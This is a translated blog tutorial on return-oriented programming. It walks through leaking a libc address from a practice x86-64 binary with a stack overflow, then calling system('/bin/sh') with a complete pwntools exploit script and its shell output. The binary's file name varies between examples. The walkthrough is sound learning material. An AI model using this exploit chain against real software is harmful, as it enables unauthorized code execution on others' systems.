---
layout: post
title: "[Pwnable] Return Oriented Programming"
description: "Build a return-oriented programming chain to leak libc and call system on x86-64."
date: 2023-12-08T18:04:42+09:00
category: "Pwnable"
source_url: "https://igunix-s.tistory.com/entry/Pwnable-Return-Oriented-Programming"
---

### 1. Introduction

---

Return-oriented programming (ROP) is one of the harder ideas to grasp when first studying binary exploitation. This walkthrough builds a simple x86-64 ROP chain.

#### Prerequisites

- Calling Convention
- Buffer Overflow
- Stack Memory
- Computer Architecture

#### What is ROP?

- Return-oriented programming uses short sequences of existing instructions, called **gadgets**, to redirect a program's control flow and perform attacker-chosen actions.
- By chaining gadgets, an attacker can carry out operations that the program did not intend to allow.

#### Tools

- We will use GDB with a helper such as pwndbg, peda, or gef, along with Python and pwntools.

The examples in this article target x86-64.

### 2. Install the tools

---

Environment: Ubuntu 22.04

The original setup uses GDB on Ubuntu.

**Install pwndbg**


```bash
git clone https://github.com/pwndbg/pwndbg
cd pwndbg
./setup.sh
```


- `setup.sh` configures GDB to load pwndbg.

**Install pwntools**


```bash
apt-get update
apt-get install python3 python3-pip python3-dev git libssl-dev libffi-dev build-essential
python3 -m pip install --upgrade pip
python3 -m pip install --upgrade pwntools
python3 -m pip install --upgrade ropgadget
```


- Install Python first, then use `pip` to install pwntools.
- Install ROPgadget to search binaries for gadgets.

**Check installation**

- pwndbg


```bash
root@LAPTOP-IAMFG96H:/# gdb -q
pwndbg: loaded 148 pwndbg commands and 47 shell commands. Type pwndbg [--shell | --all] [filter] for a list.
pwndbg: created $rebase, $ida GDB functions (can be used with print/break)
------- tip of the day (disable with set show-tips off) -------
GDB's follow-fork-mode parameter can be used to set whether to trace parent or child after fork() calls
pwndbg>
```


- Starting GDB now loads pwndbg.
- The `-q` option suppresses GDB's startup banner.

- pwntools


```bash
root@LAPTOP-IAMFG96H:/# python3
Python 3.10.6 (main, May 29 2023, 11:10:38) [GCC 11.3.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> from pwn import *
>>>
```


- In a Python shell, run `from pwn import *` to check that pwntools imports successfully.

- ROPgadget


```bash
root@LAPTOP-IAMFG96H:/# ROPgadget --binary
usage: ROPgadget [-h] [-v] [-c] [--binary <binary>] [--opcode <opcodes>]
                 [--string <string>] [--memstr <string>] [--depth <nbyte>]
                 [--only <key>] [--filter <key>] [--range <start-end>]
                 [--badbytes <byte>] [--rawArch <arch>] [--rawMode <mode>]
                 [--rawEndian <endian>] [--re <re>] [--offset <hexaddr>]
                 [--ropchain] [--thumb] [--console] [--norop] [--nojop]
                 [--callPreceded] [--nosys] [--multibr] [--all] [--noinstr]
                 [--dump] [--silent] [--align ALIGN] [--mipsrop <rtype>]
ROPgadget: error: argument --binary: expected one argument
```


### 3. How the exploit works

---

Before building a chain, map out the available gadgets, the libc address, any seccomp restrictions, and the stack layout.

Consider this program:


```bash
checksec rop_x64 # Check enabled mitigations
[*] '/test/rop_x64'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```


```cpp
int main(int argc, char *argv[]) {
    char buf[0x40] = {};

    initialize();

    read(0, buf, 0x400);
    write(1, buf, sizeof(buf));

    return 0;
}
```


`main` allocates a `0x40`-byte buffer but reads up to `0x400` bytes into it, causing a stack buffer overflow.

---

#### Exploit plan

- `checksec` shows NX enabled, but no stack canary or PIE. The binary has no function that directly gives us a shell or the flag, so we need a ROP chain.
- An open–read–write (ORW) chain could read the flag, but it would be longer. Here we will try to spawn a shell.
- The binary does not expose `system` or `execve`, so first leak a libc address, calculate the libc base, and then call `system("/bin/sh")`.


```bash
pwndbg> info func
All defined functions:

Non-debugging symbols:
0x0000000000400590  _init
0x00000000004005c0  puts@plt
0x00000000004005d0  write@plt
0x00000000004005e0  alarm@plt
0x00000000004005f0  read@plt
0x0000000000400600  __libc_start_main@plt
0x0000000000400610  signal@plt
0x0000000000400620  setvbuf@plt
0x0000000000400630  exit@plt
0x0000000000400640  __gmon_start__@plt
0x0000000000400650  _start
0x0000000000400680  deregister_tm_clones
0x00000000004006c0  register_tm_clones
0x0000000000400700  __do_global_dtors_aux
0x0000000000400720  frame_dummy
0x0000000000400746  alarm_handler
0x000000000040075e  initialize
0x00000000004007ba  main
0x0000000000400820  __libc_csu_init
0x0000000000400890  __libc_csu_fini
0x0000000000400894  _fini
```


```bash
$ ROPgadget --binary basic_rop_x64
...
0x0000000000400883 : pop rdi ; ret
0x0000000000400881 : pop rsi ; pop r15 ; ret
...
```


The binary has gadgets that load `rdi` and `rsi`, as well as `puts@plt`.

We can use them to leak the address stored in the `puts` GOT entry.


```python
from pwn import *

context.log_level = "debug" # Print sent and received data in the terminal.

p = process("./basic_x64")
e = ELF("./basic_x64")
libc = ELF("./libc.so.6")

puts_got = e.got['puts']
puts_plt = e.plt['puts']
prdi = 0x0000000000400883
prsi_r15 = 0x0000000000400881

payload = b'\x41' * 0x40 # Fill buf with placeholder bytes.
payload += b'\x42' * 0x8 # Fill the saved frame pointer with placeholder bytes.
payload += p64(prdi) + p64(puts_got)
payload += p64(prsi_r15) + p64(0) + p64(0)
payload += p64(puts_plt)

p.send(payload)

p.interactive()
```


```bash
$ python3 solve.py
...
[DEBUG] Received 0x47 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000040  50 9e 8e 0d  b5 7f 0a                               │P···│···│
    00000047
...
[*] Got EOF while reading in interactive
```


The leaked bytes `50 9e 8e 0d b5 7f` represent a `puts` address in little-endian order.

Next, parse those bytes as an address and print it.


```python
# Add this after the previous p.send(payload).
p.recvn(0x40)
puts_got = u64(p.recvn(6).ljust(8, b'\x00'))
libc_base = puts_got - libc.sym['puts']
print("puts_got:", hex(puts_got))
print("libc_base:", hex(libc_base))
```


```bash
puts_got: 0x7f0eaa9c2e50
libc_base: 0x7f0eaa941f80
```


The leak prints as expected.

One detail is wrong: a mapped libc base should be page-aligned, but the computed `libc_base` ends in `f80` instead of `000`.

- The `libc.so.6` used for the calculation does not match the libc loaded by this local target, so its `puts` offset is wrong.
- A payload can therefore behave differently against a local process and a remote server using another libc.
- To continue locally, use the libc file from the local environment.


```bash
puts_got: 0x7f07fc51ee50
libc_base: 0x7f07fc49e000
```


With the matching libc file, the calculated base is page-aligned.

### 4. Exploit

---

With the libc base known, there are three possible ways to construct the next stage:

1. Write `/bin/sh` to a writable address, such as `.bss` or the stack, and pass that address in `rdi` to `system`.
2. Find an existing `/bin/sh` string in libc and pass its address in `rdi` to `system`.
3. Use `one_gadget` (left for a later article).

We will use the second method.


```python
from pwn import *

context.log_level = "debug" # Print sent and received data in the terminal.

p = process("./basic_rop_x64")
e = ELF("./basic_rop_x64")
libc = ELF("./libc.so.6")

puts_got = e.got['puts']
puts_plt = e.plt['puts']
read_plt = e.plt['read']
prdi = 0x0000000000400883
prsi_r15 = 0x0000000000400881

payload = b'\x41' * 0x40 # Fill buf with placeholder bytes.
payload += b'\x42' * 0x8 # Fill the saved frame pointer with placeholder bytes.
payload += p64(prdi) + p64(puts_got)
payload += p64(prsi_r15) + p64(0) + p64(0)
payload += p64(puts_plt)
payload += p64(e.sym['main']) # Return to main for another input.

p.send(payload)

p.recvn(0x40)
puts_got = u64(p.recvn(6).ljust(8, b'\x00'))
libc_base = puts_got - libc.sym['puts']
print("puts_got:", hex(puts_got))
print("libc_base:", hex(libc_base))

system = libc_base + libc.sym['system'] # Calculate the system address.
binsh = libc_base + list(libc.search(b'/bin/sh'))[0] # Calculate the /bin/sh string address.

payload = b'\x41' * 0x48
payload += p64(prdi) + p64(binsh)
payload += p64(system)

p.send(payload)

p.interactive()
```


```python
$ python3 solve.py
...
[*] Switching to interactive mode

[DEBUG] Received 0x40 bytes:
    b'A' * 0x40
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA$ id
[DEBUG] Sent 0x3 bytes:
    b'id\n'
[DEBUG] Received 0x27 bytes:
    b'uid=0(root) gid=0(root) groups=0(root)\n'
uid=0(root) gid=0(root) groups=0(root)
$
```


- The exploit successfully opens a shell.

### 5. Notes

---

#### Stack alignment

- Even when the payload looks correct, the call to `system` may fail because the stack is misaligned. Adding a single `ret` gadget before `system` often restores the alignment expected by x86-64 code.

#### Another possible chain

- With a large enough value in `rdx`, another approach is to overwrite a writable GOT entry under partial RELRO, write `/bin/sh` into `.bss`, and call through the overwritten entry. That can avoid returning to `main` for another input round.

This concludes the ROP walkthrough.


---

Translated from the original Korean article on [Tistory](https://igunix-s.tistory.com/entry/Pwnable-Return-Oriented-Programming).
